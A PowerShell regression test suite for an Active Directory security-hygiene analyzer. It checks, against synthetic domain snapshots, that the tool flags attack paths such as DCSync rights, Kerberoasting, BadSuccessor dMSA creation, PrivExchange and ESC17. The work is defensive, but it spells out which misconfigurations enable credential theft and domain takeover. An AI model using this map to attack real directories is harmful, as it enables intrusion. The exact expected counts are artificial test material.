<#
.SYNOPSIS
    IDWolf regression suite. Regenerates the synthetic snapshots, runs the
    analyzer and checks exact expected results. Exit code 1 on failure.
#>
[CmdletBinding()]
Param()

$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot -Parent
. (Join-Path $root 'lib\Common.ps1')
. (Join-Path $root 'lib\Checks.ps1')
. (Join-Path $root 'lib\Reporting.ps1')
. (Join-Path $root 'lib\Graph.ps1')
. (Join-Path $root 'lib\AI.ps1')
. (Join-Path $root 'lib\ChecksHost.ps1')
. (Join-Path $root 'lib\ChecksEntra.ps1')
. (Join-Path $root 'lib\Compliance.ps1')
. (Join-Path $root 'lib\Wizard.ps1')

$tmp =Join-Path ([System.IO.Path]::GetTempPath()) "idwolf_regression_$PID"
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
$script:Failures = 0; $script:Passed = 0

function Assert-True {
    param([bool]$Condition, [string]$Message)
    if ($Condition) { $script:Passed++ } else { $script:Failures++; Write-Host "  FAIL: $Message" -ForegroundColor Red }
}

$config = @{ KrbtgtMaxAgeDays = 180; KrbtgtCriticalDays = 365; PrivInactiveDays = 90; InactiveDays = 180; NeverLoggedOnGraceDays = 90
    StaleComputerDays = 90; PasswordMaxAgeDays = 365; MinPasswordLength = 12; MaxDomainAdmins = 5; LapsOverdueDays = 30; BuiltinAdminRecentDays = 30; DcPasswordMaxAgeDays = 90
    ComputerPasswordMaxAgeDays = 90 }

function Invoke-Analysis {
    param($Snap)
    $script:RefDate = ConvertTo-UtcDate $Snap.meta.collectedAtUtc
    $idx = New-SnapshotIndex -Snapshot $Snap
    $pm = Get-PrivilegedMap -Index $idx
    $f = @(Invoke-ADHygieneChecks -Snapshot $Snap -Index $idx -PrivMap $pm -Config $config)
    return [PSCustomObject]@{ Findings = $f; Index = $idx; PrivMap = $pm; NotEvaluated = @(Get-NotEvaluatedChecks -Index $idx -Snapshot $Snap) }
}
function Has { param($R, [string]$Type, [string]$Object, [string]$Severity = '')
    return @($R.Findings | Where-Object { $_.Type -eq $Type -and $_.Object -eq $Object -and (-not $Severity -or $_.Severity -eq $Severity) }).Count -gt 0 }

& (Join-Path $PSScriptRoot 'New-SyntheticSnapshot.ps1') -Scenario demo -OutFile (Join-Path $tmp 'demo.json') | Out-Null
& (Join-Path $PSScriptRoot 'New-SyntheticSnapshot.ps1') -Scenario partial -OutFile (Join-Path $tmp 'partial.json') | Out-Null

# ------------------------------------------------------------------ demo
Write-Host "[demo]"
$demo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$r = Invoke-Analysis $demo
$bySev = @{}; foreach ($s in 'Critical', 'High', 'Medium', 'Low') { $bySev[$s] = @($r.Findings | Where-Object { $_.Severity -eq $s }).Count }
Write-Host ("  {0} findings (C {1} / H {2} / M {3} / L {4}), {5} Tier 0 principals" -f $r.Findings.Count, $bySev.Critical, $bySev.High, $bySev.Medium, $bySev.Low, $r.PrivMap.Principals.Count)
Assert-True ($r.Findings.Count -eq 252) "demo total findings: expected 252, got $($r.Findings.Count)"
Assert-True ($bySev.Critical -eq 28 -and $bySev.High -eq 88 -and $bySev.Medium -eq 100 -and $bySev.Low -eq 36) "demo severity split: expected 28/88/100/36 (got $($bySev.Critical)/$($bySev.High)/$($bySev.Medium)/$($bySev.Low))"
Assert-True (Has $r 'obsolete_os' 'EVILPC$' 'Medium') 'demo: Windows 10 is out of support at the snapshot date'
# New checks: DSRM logon behavior on a DC, tombstone lifetime below 180, Tier 0 accounts
# that log on with a reusable password (not in Protected Users, no smart card).
Assert-True ((Has $r 'dsrm_logon_behavior' 'dc02.moosebank.local' 'High') -and @($r.Findings | Where-Object { $_.Type -eq 'dsrm_logon_behavior' }).Count -eq 1) 'demo: DsrmAdminLogonBehavior=2 on DC02 flagged, DC01 (0) clean'
Assert-True (Has $r 'tombstone_lifetime_low' 'moosebank.local' 'Low') 'demo: tombstone lifetime below 180 days flagged'
# Hybrid keys, Kerberos ticket lifetimes, NTLM auditing, Exchange on the domain head.
Assert-True (Has $r 'azuread_sso_key_old' 'AZUREADSSOACC$' 'High') 'demo: Seamless SSO key not rolled over for 400 days (High)'
Assert-True (-not (Has $r 'stale_computer' 'AZUREADSSOACC$')) 'demo: AZUREADSSOACC$ never logs on, but is not reported as a stale computer'
Assert-True (Has $r 'cloud_kerberos_trust_key_old' 'krbtgt_AzureAD' 'Medium') 'demo: krbtgt_AzureAD key older than the krbtgt threshold (Medium)'
Assert-True (-not (Has $r 'rodc_krbtgt_password_old' 'krbtgt_AzureAD')) 'demo: krbtgt_AzureAD is not taken for an RODC krbtgt'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'kerberos_ticket_lifetime_long' -and $_.Object -eq 'Default Domain Policy' -and $_.Detail -match 'MaxRenewAge = 30 days' -and $_.Detail -notmatch 'MaxTicketAge' }).Count -eq 1) 'demo: 30-day ticket renewal flagged, default ticket age not'
Assert-True (Has $r 'ntlm_not_restricted' 'Domain Controllers' 'Low') 'demo: no GPO audits or restricts NTLM on the DCs'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'dangerous_ace_tier0' -and $_.Object -eq 'MOOSEBANK\Exchange Windows Permissions' -and $_.Severity -eq 'Critical' -and $_.Detail -match 'PrivExchange' }).Count -eq 1) 'demo: Exchange WriteDacl on the domain head flagged with the PrivExchange note'
$snapOldK = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($gg in @($snapOldK.gpo.gpos)) { $gg.PSObject.Properties.Remove('kerberosPolicy') }
$rOldK = Invoke-Analysis $snapOldK
Assert-True ((@($rOldK.NotEvaluated | ForEach-Object { $_.Type }) -contains 'kerberos_ticket_lifetime_long') -and -not (Has $rOldK 'kerberos_ticket_lifetime_long' 'Default Domain Policy') -and (Has $rOldK 'ntlm_not_restricted' 'Domain Controllers')) 'older snapshot without the Kerberos policy: lifetimes not evaluated, NTLM check still runs'
$snapNtlm = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$dcPol = @($snapNtlm.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Controllers Policy' })[0]
$dcPol.registryValues | Add-Member -NotePropertyName 'MACHINE\System\CurrentControlSet\Services\Netlogon\Parameters\AuditNTLMInDomain' -NotePropertyValue '4,7'
Assert-True (-not (Has (Invoke-Analysis $snapNtlm) 'ntlm_not_restricted' 'Domain Controllers')) 'NTLM auditing in the domain set on the DCs: no finding'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'privileged_logon_unrestricted' -and $_.Severity -eq 'Medium' }).Count -eq 14) "demo: Tier 0 accounts with a reusable password (expected 14, got $(@($r.Findings | Where-Object { $_.Type -eq 'privileged_logon_unrestricted' }).Count))"
Assert-True ($r.PrivMap.Principals.Count -eq 17) "demo Tier 0 principals: expected 17, got $($r.PrivMap.Principals.Count)"
$demoNE = @($r.NotEvaluated | ForEach-Object { $_.Type })
Assert-True (($demoNE -contains 'dangerous_ace_anywhere') -and ($demoNE -contains 'laps_readers') -and ($demoNE -contains 'kds_root_key_readable') -and ($demoNE -contains 'pwq_empty_password') -and ($demoNE.Count -eq 8)) "demo (non-deep): dangerous_ace_anywhere + kds_root_key_readable + laps_readers + 5 pwq not evaluated (got $($demoNE -join ','))"

# Operational health (replication / DHCP / backup) fires in a normal collection.
Assert-True (Has $r 'replication_failures' 'dc02.moosebank.local' 'Medium') 'health: consecutive replication failures flagged'
Assert-True (Has $r 'replication_stale' 'rodc01.moosebank.local' 'Medium') 'health: stale replication (no recent success) flagged'
Assert-True (-not (Has $r 'replication_stale' 'dc01.moosebank.local')) 'health: healthy recent replication not flagged'
Assert-True (Has $r 'ad_backup_overdue' 'moosebank.local' 'High') 'health: AD backup overdue (>7 days) flagged'
Assert-True (Has $r 'dhcp_on_dc' 'dc02.moosebank.local' 'Medium') 'health: DHCP authorized on a domain controller flagged'

# Health checks taken from DC health scripts (FSMO, reachability, time, disk, services).
Assert-True (Has $r 'fsmo_holder_invalid' 'InfrastructureMaster' 'High') 'health: FSMO role on a removed DC'
Assert-True (-not (Has $r 'fsmo_holder_invalid' 'PDCEmulator')) 'health: FSMO role on a current DC not flagged'
Assert-True (Has $r 'dc_unreachable' 'rodc01.moosebank.local' 'Medium') 'health: DC not answering LDAP'
Assert-True (Has $r 'dc_time_skew' 'domain controllers' 'Medium') 'health: 95 s clock spread between DCs'
Assert-True ((Has $r 'dc_low_disk' 'dc02.moosebank.local' 'Medium') -and -not (Has $r 'dc_low_disk' 'dc01.moosebank.local')) 'health: low disk on DC02 only'
Assert-True (Has $r 'dc_service_stopped' 'dc02.moosebank.local' 'High') 'health: stopped DFSR flagged'
# Without admin rights on the DCs, only disk/services are "not evaluated"; replication still is.
$snapHs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapHs.meta.collectionErrors = @([PSCustomObject]@{ section = 'health.dcState'; message = 'Access denied (synthetic)' })
$neHs = @(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $snapHs) -Snapshot $snapHs | ForEach-Object { $_.Type })
Assert-True (($neHs -contains 'dc_low_disk') -and ($neHs -contains 'dc_service_stopped') -and -not ($neHs -contains 'replication_failures') -and -not ($neHs -contains 'fsmo_holder_invalid')) 'health: a dcState failure only affects disk and service checks'
# An older snapshot without the new health data: those checks are not evaluated, the old ones still are.
$snapHo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($pp in 'fsmo', 'dcReachability', 'dcTime', 'dcState') { $snapHo.health.PSObject.Properties.Remove($pp) }
$neHo = @(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $snapHo) -Snapshot $snapHo | ForEach-Object { $_.Type })
Assert-True (($neHo -contains 'fsmo_holder_invalid') -and ($neHo -contains 'dc_time_skew') -and -not ($neHo -contains 'ad_backup_overdue')) 'health: older snapshot marks only the new health checks not evaluated'
# Child domain: same snapshot with the domain SID swapped for a child's, the forest root elsewhere, no Enterprise /
# Schema Admins groups here, and the root's Enterprise Admins as a foreign member of the builtin Administrators.
$rootSidX = 'S-1-5-21-1111111111-2222222222-3333333333'; $childSidX = 'S-1-5-21-4444444444-5555555555-6666666666'
function New-ChildSnapshot { param([string]$FspSid)
    $cj = (Get-Content -Raw (Join-Path $tmp 'demo.json')).Replace($rootSidX, $childSidX) | ConvertFrom-Json
    $cj.domain.dnsRoot = 'child.moosebank.local'; $cj.domain.netbios = 'CHILD'; $cj.domain.forestRootSid = $rootSidX
    $eaDn = @($cj.groups | Where-Object { $_.sid -eq "$childSidX-519" })[0].distinguishedName
    $cj.groups = @($cj.groups | Where-Object { $_.sid -ne "$childSidX-519" -and $_.sid -ne "$childSidX-518" })
    $fsp = [PSCustomObject]@{ distinguishedName = "CN=$FspSid-519,CN=ForeignSecurityPrincipals,DC=child,DC=moosebank,DC=local"; sid = "$FspSid-519"; name = 'MOOSEBANK\Enterprise Admins' }
    $cj.foreignPrincipals = @($cj.foreignPrincipals) + @($fsp)
    foreach ($g in @($cj.groups | Where-Object { $_.sid -eq 'S-1-5-32-544' })) { $g.members = @(@($g.members | Where-Object { "$_" -ne $eaDn }) + $fsp.distinguishedName) }
    $tf = Join-Path $tmp "child_$($FspSid.Substring($FspSid.Length - 4)).json"
    [System.IO.File]::WriteAllText($tf, ($cj | ConvertTo-Json -Depth 20), (New-Object System.Text.UTF8Encoding($false)))
    return (Import-ADSnapshot $tf)
}
$rChild = Invoke-Analysis (New-ChildSnapshot $rootSidX)
Assert-True ($rChild.PrivMap.Principals.Count -gt 0) 'child domain: Tier 0 resolves with the forest root elsewhere'
Assert-True (-not (Has $rChild 'privileged_foreign_member' 'MOOSEBANK\Enterprise Admins')) "child domain: the forest root's Enterprise Admins in the builtin Administrators is not a finding"
Assert-True (Has $rChild 'privileged_foreign_member' 'PARTNER\ext.admin') 'child domain: a really foreign member is still flagged'
$rChildOther = Invoke-Analysis (New-ChildSnapshot 'S-1-5-21-7777777777-8888888888-9999999999')
Assert-True (Has $rChildOther 'privileged_foreign_member' 'MOOSEBANK\Enterprise Admins') 'child domain: an RID 519 group of any other domain is still flagged'
# Membership resolution
Assert-True (Test-IsPrivileged $r.PrivMap $r.Index.ByDn[($demo.users | Where-Object samAccountName -eq 'loop.user').distinguishedName.ToLower()]) 'nested group with cycle resolved (loop.user privileged)'
# PS 5.1 can hand back a member as an object: it must resolve, not throw.
Assert-True ((Get-DnString ([PSCustomObject]@{ distinguishedName = 'CN=x,DC=test,DC=com' })) -eq 'CN=x,DC=test,DC=com') 'Get-DnString extracts DN from an object member'
Assert-True ((Get-DnString 'CN=y,DC=test,DC=com') -eq 'CN=y,DC=test,DC=com') 'Get-DnString passes a string member through'
$objMemberGroup = [PSCustomObject]@{ distinguishedName = 'CN=ObjMemberGrp,DC=test,DC=com'; name = 'ObjMemberGrp'; sid = 'S-1-5-21-9-9-9-4001'; members = @([PSCustomObject]@{ distinguishedName = ($demo.users | Where-Object samAccountName -eq 'adm.neri').distinguishedName }) }
$objMemberGroup | Add-Member -NotePropertyName '_type' -NotePropertyValue 'group' -Force
$em = @(Get-EffectiveMembers $r.Index $objMemberGroup)
Assert-True (@($em | Where-Object { $_.Principal -and $_.Principal.samAccountName -eq 'adm.neri' }).Count -eq 1) 'Get-EffectiveMembers resolves an object-shaped member without throwing'
Assert-True (Has $r 'hidden_primary_group' 'hidden.admin' 'Critical') 'primaryGroupID 512 detected as Critical'
Assert-True (Test-IsPrivileged $r.PrivMap $r.Index.ByDn[($demo.users | Where-Object samAccountName -eq 'hidden.admin').distinguishedName.ToLower()]) 'primaryGroupID member counted as Tier 0'
Assert-True (-not (Has $r 'privileged_account_delegable' 'adm.rossi')) 'NOT_DELEGATED respected (adm.rossi)'
Assert-True (Has $r 'privileged_foreign_member' 'PARTNER\ext.admin') 'foreign security principal in Administrators'
Assert-True (Has $r 'privileged_computer_member' 'SRV-BACKUP01$') 'computer in Administrators'

# Kerberos
Assert-True (Has $r 'krbtgt_password_old' 'krbtgt' 'Critical') 'krbtgt 1500 days = Critical'
Assert-True (Has $r 'privileged_kerberoastable' 'svc_sql_admin') 'privileged SPN account'
Assert-True (Has $r 'kerberoastable_user' 'svc_web' 'High') 'SPN account with old password = High'
Assert-True (Has $r 'spn_account_rc4' 'svc_backup' 'High') 'RC4-only SPN account = High'
Assert-True (Has $r 'asrep_roastable' 'adm.gialli' 'Critical') 'privileged AS-REP roastable = Critical'
Assert-True (Has $r 'constrained_delegation_protocol_transition' 'svc_iis_deleg' 'Critical') 'protocol transition to DC = Critical'
Assert-True (Has $r 'rbcd_configured' 'DC01$' 'Critical') 'RBCD on DC = Critical'
Assert-True (-not (Has $r 'unconstrained_delegation' 'DC01$')) 'DCs excluded from unconstrained delegation'
Assert-True (-not (Has $r 'kerberoastable_user' 'gmsa_sql$')) 'gMSA not reported as Kerberoastable'
Assert-True (-not (Has $r 'kerberoastable_user' 'krbtgt')) 'krbtgt not reported as Kerberoastable'

# Accounts / domain / permissions
Assert-True (-not (Has $r 'password_in_description' 'laura.conti')) 'no false positive on "passaggio"'
Assert-True (Has $r 'sid_history' 'evil.user' 'Critical') 'same-domain privileged sIDHistory = Critical'
Assert-True (Has $r 'sid_history' 'migrated.user' 'Medium') 'foreign sIDHistory = Medium'
Assert-True (-not (Has $r 'laps_missing' 'LINUX01$')) 'non-Windows skipped for LAPS'
Assert-True (-not (Has $r 'laps_missing' 'WKS-W7-01$')) 'stale computer skipped for LAPS'
Assert-True (Has $r 'fgpp_weak' 'PSO-Admins' 'High') 'weak FGPP on Domain Admins = High'
Assert-True (Has $r 'dcsync_rights' 'MOOSEBANK\backdoor.user' 'Critical') 'DCSync backdoor = Critical'
Assert-True (Has $r 'dcsync_rights' 'MOOSEBANK\MSOL_a1b2c3d4e5f6' 'High') 'Entra Connect account = High'
Assert-True (Has $r 'dangerous_ace_tier0' 'MOOSEBANK\Helpdesk' 'High') 'inherit-only reset password ACE = High'
Assert-True (-not (Has $r 'dangerous_ace_tier0' 'NT AUTHORITY\Authenticated Users')) 'Deny ACE ignored'
Assert-True (-not (Has $r 'dangerous_ace_tier0' 'NT AUTHORITY\SELF')) 'default SELF ACE ignored'
Assert-True (-not (Has $r 'dangerous_ace_tier0' 'BUILTIN\Account Operators')) 'default Account Operators GenericAll on Group Policy Creator Owners ignored'
# The same ACE is only expected on GPCO: on another Tier 0 group, or on GPCO with adminCount 1, it is flagged.
$snapAo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$aoAcl = @($snapAo.acls | Where-Object { $_.target -eq 'Group:Domain Admins' })[0]
$aoAcl.aces = @($aoAcl.aces) + @([PSCustomObject]@{ sid = 'S-1-5-32-548'; name = 'BUILTIN\Account Operators'; rights = 'GenericAll'; accessType = 'Allow'; objectType = '00000000-0000-0000-0000-000000000000'; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'None'; isInherited = $false })
Assert-True (Has (Invoke-Analysis $snapAo) 'dangerous_ace_tier0' 'BUILTIN\Account Operators' 'Critical') 'Account Operators GenericAll on Domain Admins still flagged'
$snapAo2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapAo2.groups | Where-Object { $_.sid -match '-520$' })[0].adminCount = 1
Assert-True (Has (Invoke-Analysis $snapAo2) 'dangerous_ace_tier0' 'BUILTIN\Account Operators') 'Account Operators ACE on a protected (adminCount=1) GPCO still flagged'
# PrivExchange: Exchange Windows Permissions with WriteDacl on the domain head (no fixed SID, matched as any non-Tier 0 principal).
$snapEx = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$exAcl = @($snapEx.acls | Where-Object { $_.target -eq 'DomainRoot' })[0]
$exAcl.aces = @($exAcl.aces) + @([PSCustomObject]@{ sid = 'S-1-5-21-1000-2000-3000-1150'; name = 'MOOSEBANK\Exchange Windows Permissions'; rights = 'WriteDacl'; accessType = 'Allow'; objectType = '00000000-0000-0000-0000-000000000000'; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'None'; isInherited = $false })
Assert-True (Has (Invoke-Analysis $snapEx) 'dangerous_ace_tier0' 'MOOSEBANK\Exchange Windows Permissions') 'PrivExchange: Exchange Windows Permissions WriteDacl on the domain head is flagged'
# BadSuccessor: silent without a Windows Server 2025 DC; with one, severity follows its patch level.
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' }).Count -eq 0 -and $demoNE -notcontains 'badsuccessor_dmsa_create') 'BadSuccessor: evaluated and silent without a 2025 DC'
function New-Dc2025Snapshot {
    param($Ubr, [switch]$NoState)
    $s = Import-ADSnapshot (Join-Path $tmp 'demo.json')
    $s.domainControllers = @($s.domainControllers) + @([PSCustomObject]@{ name = 'DC03'; hostName = 'dc03.moosebank.local'; operatingSystem = 'Windows Server 2025 Datacenter'; osVersion = '10.0 (26100)'; isGlobalCatalog = $true; isReadOnly = $false; site = 'Milano'; fsmoRoles = @(); computerDN = "CN=DC03,OU=Domain Controllers,DC=moosebank,DC=local" })
    if (-not $NoState) { $s.health.dcState = @($s.health.dcState) + @([PSCustomObject]@{ dc = 'dc03.moosebank.local'; osBuild = '26100'; osUbr = $Ubr; error = '' }) }
    return $s
}
$rBs = Invoke-Analysis (New-Dc2025Snapshot -Ubr 4652)
$bs = @($rBs.Findings | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' })
Assert-True ((($bs | ForEach-Object { "$($_.Object)=$($_.Severity)" }) -join ',') -eq 'MOOSEBANK\Exchange Windows Permissions=High,MOOSEBANK\Helpdesk=High,MOOSEBANK\IT-Ops=High') "BadSuccessor: Exchange Windows Permissions (WriteDacl on the domain), Helpdesk (CreateChild dMSA) and IT-Ops (owner) only, High on an unpatched DC (got $(($bs | ForEach-Object { "$($_.Object)=$($_.Severity)" }) -join ','))"
Assert-True ($bs[0].Detail -match '^WriteDacl on DC=moosebank' -and $bs[1].Detail -match '^CreateChild\(dMSA\) on OU=Workstations,OU=MooseBank,DC=moosebank,DC=local\. Windows Server 2025 DC\(s\): DC03 \(build 26100\.4652, not patched\)\.$' -and $bs[2].Detail -match '^owner on OU=ServiceAccounts') "BadSuccessor: detail names the right, the OU and the DC (got $($bs.Detail -join ' | '))"
$rBsP = Invoke-Analysis (New-Dc2025Snapshot -Ubr 4946)
Assert-True (@($rBsP.Findings | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' -and $_.Severity -eq 'Medium' }).Count -eq 3) 'BadSuccessor: Medium once every 2025 DC has the August 2025 update'
$rBsU = Invoke-Analysis (New-Dc2025Snapshot -NoState)
Assert-True ((Has $rBsU 'badsuccessor_dmsa_create' 'MOOSEBANK\Helpdesk' 'High') -and @($rBsU.Findings | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' })[0].Detail -match 'DC03 \(patch level not read\)') 'BadSuccessor: unread patch level stays High'
$sBsC = New-Dc2025Snapshot -Ubr 4652
$sBsC.ouAcls = @($sBsC.ouAcls) + @([PSCustomObject]@{ target = 'ou:CN=Computers'; distinguishedName = "CN=Computers,DC=moosebank,DC=local"; objectClass = 'container'; ownerSid = "$($rBs.Index.DomainSid)-512"; ownerName = 'MOOSEBANK\Domain Admins'
        aces = @([PSCustomObject]@{ sid = 'S-1-5-11'; name = 'NT AUTHORITY\Authenticated Users'; rights = 'CreateChild'; accessType = 'Allow'; objectType = '00000000-0000-0000-0000-000000000000'; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'None'; isInherited = $false }) })
Assert-True (Has (Invoke-Analysis $sBsC) 'badsuccessor_dmsa_create' 'NT AUTHORITY\Authenticated Users' 'Critical') 'BadSuccessor: Authenticated Users CreateChild(all) on an unpatched DC is Critical'
$sBsO = New-Dc2025Snapshot -Ubr 4652
$sBsO.PSObject.Properties.Remove('ouAcls')
$rBsO = Invoke-Analysis $sBsO
Assert-True (@($rBsO.Findings | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' }).Count -eq 0 -and @($rBsO.NotEvaluated | Where-Object { $_.Type -eq 'badsuccessor_dmsa_create' -and $_.Reason -match 'older collector' }).Count -eq 1) 'BadSuccessor: older snapshot without OU ACLs is not evaluated, not clean'
# SCCM: Helpdesk can create objects in System Management; the site server SRV-APP01 is expected.
$sccmF = @($r.Findings | Where-Object { $_.Type -eq 'sccm_system_management_writable' })
Assert-True ($sccmF.Count -eq 1 -and (Has $r 'sccm_system_management_writable' 'MOOSEBANK\Helpdesk' 'High') -and $sccmF[0].Detail -match '^CreateChild on CN=System Management\. Site servers with rights there: MOOSEBANK\\SRV-APP01\$\. Management points published: srv-app01\.moosebank\.local \(site MB1\)\.$') "SCCM: a non-site-server writer flagged, the site server and management point listed (got $($sccmF.Detail -join ' | '))"
$sSccm = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$sccmGroupSid = "$($rBs.Index.DomainSid)-1190"
$sSccm.groups = @($sSccm.groups) + @([PSCustomObject]@{ name = 'SCCM Site Servers'; samAccountName = 'SCCM Site Servers'; distinguishedName = "CN=SCCM Site Servers,CN=Users,DC=moosebank,DC=local"; sid = $sccmGroupSid; groupScope = 'Global'; groupCategory = 'Security'; adminCount = 0; members = @("CN=SRV-APP01,OU=Servers,OU=MooseBank,DC=moosebank,DC=local") })
$sSccm.sccm.acl.aces = @($sSccm.sccm.acl.aces) + @(
    [PSCustomObject]@{ sid = $sccmGroupSid; name = 'MOOSEBANK\SCCM Site Servers'; rights = 'GenericAll'; accessType = 'Allow'; objectType = '00000000-0000-0000-0000-000000000000'; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'All'; isInherited = $false }
    [PSCustomObject]@{ sid = "$($rBs.Index.DomainSid)-515"; name = 'MOOSEBANK\Domain Computers'; rights = 'GenericWrite'; accessType = 'Allow'; objectType = '00000000-0000-0000-0000-000000000000'; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'All'; isInherited = $false })
$rSccm = Invoke-Analysis $sSccm
Assert-True ((Has $rSccm 'sccm_system_management_writable' 'MOOSEBANK\Domain Computers' 'Critical') -and -not (Has $rSccm 'sccm_system_management_writable' 'MOOSEBANK\SCCM Site Servers') -and @($rSccm.Findings | Where-Object { $_.Type -eq 'sccm_system_management_writable' })[0].Detail -match 'SCCM Site Servers') 'SCCM: a group of site servers only is expected, Domain Computers is not (Critical)'
$sSccmN = Import-ADSnapshot (Join-Path $tmp 'demo.json'); $sSccmN.sccm = [PSCustomObject]@{ present = $false }
$rSccmN = Invoke-Analysis $sSccmN
Assert-True (@($rSccmN.Findings | Where-Object { $_.Type -eq 'sccm_system_management_writable' }).Count -eq 0 -and @($rSccmN.NotEvaluated | Where-Object { $_.Type -eq 'sccm_system_management_writable' }).Count -eq 0) 'SCCM: no System Management container is no SCCM, evaluated and clean'
$sSccmO = Import-ADSnapshot (Join-Path $tmp 'demo.json'); $sSccmO.PSObject.Properties.Remove('sccm')
$rSccmO = Invoke-Analysis $sSccmO
Assert-True (@($rSccmO.Findings | Where-Object { $_.Type -eq 'sccm_system_management_writable' }).Count -eq 0 -and @($rSccmO.NotEvaluated | Where-Object { $_.Type -eq 'sccm_system_management_writable' -and $_.Reason -match 'older collector' }).Count -eq 1) 'SCCM: older snapshot without the container is not evaluated, not clean'
# ESC17: WSUS over HTTPS (DC GPO) and MooseESC15 (supplied subject, server authentication, Domain Users).
$e17 = @($r.Findings | Where-Object { $_.Type -eq 'adcs_esc17' })
Assert-True ($e17.Count -eq 1 -and $e17[0].Object -eq 'Moose ESC15 SchemaV1' -and $e17[0].Detail -match 'server authentication EKU' -and $e17[0].Detail -match 'https://wsus02\.moosebank\.local:8531 \(GPO MooseBank DC Extra\)') "ESC17: template issuing server certificates for any name with WSUS over HTTPS (got $($e17.Object -join ', '))"
$sE17 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($g in @($sE17.gpo.gpos)) { if ($g.registryValues.PSObject.Properties['MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate\WUServer'] -and "$($g.registryValues.'MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate\WUServer')" -match 'https') { $g.registryValues.PSObject.Properties.Remove('MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate\WUServer') } }
Assert-True (@((Invoke-Analysis $sE17).Findings | Where-Object { $_.Type -eq 'adcs_esc17' }).Count -eq 0) 'ESC17: no WSUS over HTTPS, no finding'
$sw = @($r.Findings | Where-Object { $_.Type -eq 'sysvol_writable' })
Assert-True ($sw.Count -eq 1 -and $sw[0].Object -eq 'NETLOGON (scripts)' -and $sw[0].Severity -eq 'Critical' -and $sw[0].Detail -match 'MOOSEBANK\\Domain Users \(Modify' -and $sw[0].Detail -notmatch 'Server Operators|Authenticated') "SYSVOL: NETLOGON writable by Domain Users, defaults and GPCO ignored (got $($sw.Detail))"
$snapSw = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapSw.sysvol.PSObject.Properties.Remove('folderAcls')
$rSw = Invoke-Analysis $snapSw
Assert-True (@($rSw.Findings | Where-Object { $_.Type -eq 'sysvol_writable' }).Count -eq 0 -and @($rSw.NotEvaluated | Where-Object { $_.Type -eq 'sysvol_writable' }).Count -eq 1 -and @($rSw.NotEvaluated | Where-Object { $_.Type -eq 'gpp_cpassword' }).Count -eq 0) 'SYSVOL: folder permissions not evaluated on an older snapshot, the rest of the SYSVOL scan still counts'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'trust_rc4' -and $_.Detail -match 'last changed 400 days ago' }).Count -eq 1) 'trust_rc4 shows the age of the trust key'
Assert-True (Has $r 'trust_sid_filtering_disabled' 'legacy-forest.local') 'forest trust with SID history'
Assert-True (-not (@($r.Findings | Where-Object { $_.Object -eq 'child.moosebank.local' }).Count)) 'intra-forest trust ignored'
Assert-True (Has $r 'trust_inactive' 'partner.example' 'Low') 'trust untouched for 400 days flagged as inactive'
Assert-True (Has $r 'schema_java_objects' 'moosebank.local' 'Low') 'Java classes in the schema flagged'
Assert-True (Has $r 'dns_zone_create_child' 'moosebank.local' 'Medium') 'Authenticated Users CreateChild on the zone flagged'
Assert-True (Has $r 'smartcard_password_not_rotated' 'sc.bianchi' 'Medium') 'smart-card-only account with a 900-day hash flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'smartcard_password_not_rotated' -and $_.Detail -match 'rotation: off' }).Count -eq 1) 'smart-card finding reports the domain rotation setting'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'smartcard_password_not_rotated' }).Count -eq 1) 'only the stale smart-card account is flagged'
Assert-True (Has $r 'schema_class_poss_superior' 'msExchStorageGroup' 'High') 'msExchStorageGroup with computer in possSuperiors flagged (CVE-2021-34470)'
Assert-True (-not (Has $r 'schema_class_poss_superior' 'mooseDevice')) 'possSuperiors class that does not inherit from container not flagged'
$snapDnsOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($zz in @($snapDnsOld.dns.zones)) { $zz.PSObject.Properties.Remove('createChildSids') }
$rDnsOld = Invoke-Analysis $snapDnsOld
Assert-True (-not (Has $rDnsOld 'dns_zone_create_child' 'moosebank.local') -and @($rDnsOld.NotEvaluated | Where-Object { $_.Type -eq 'dns_zone_create_child' }).Count -eq 1) 'dns_zone_create_child not evaluated (and silent) without zone ACLs'
Assert-True (Has $rDnsOld 'dns_insecure_updates' 'moosebank.local') 'other DNS checks still run on an older snapshot'
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -eq 'schema_java_objects' }).Count -eq 0) 'schema_java_objects evaluated on the demo snapshot'
Assert-True (-not (Has $r 'trust_inactive' 'legacy-forest.local')) 'recently rotated trust not flagged inactive'
$snapOldTrust = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($tt in @($snapOldTrust.trusts)) { $tt.PSObject.Properties.Remove('whenChanged') }
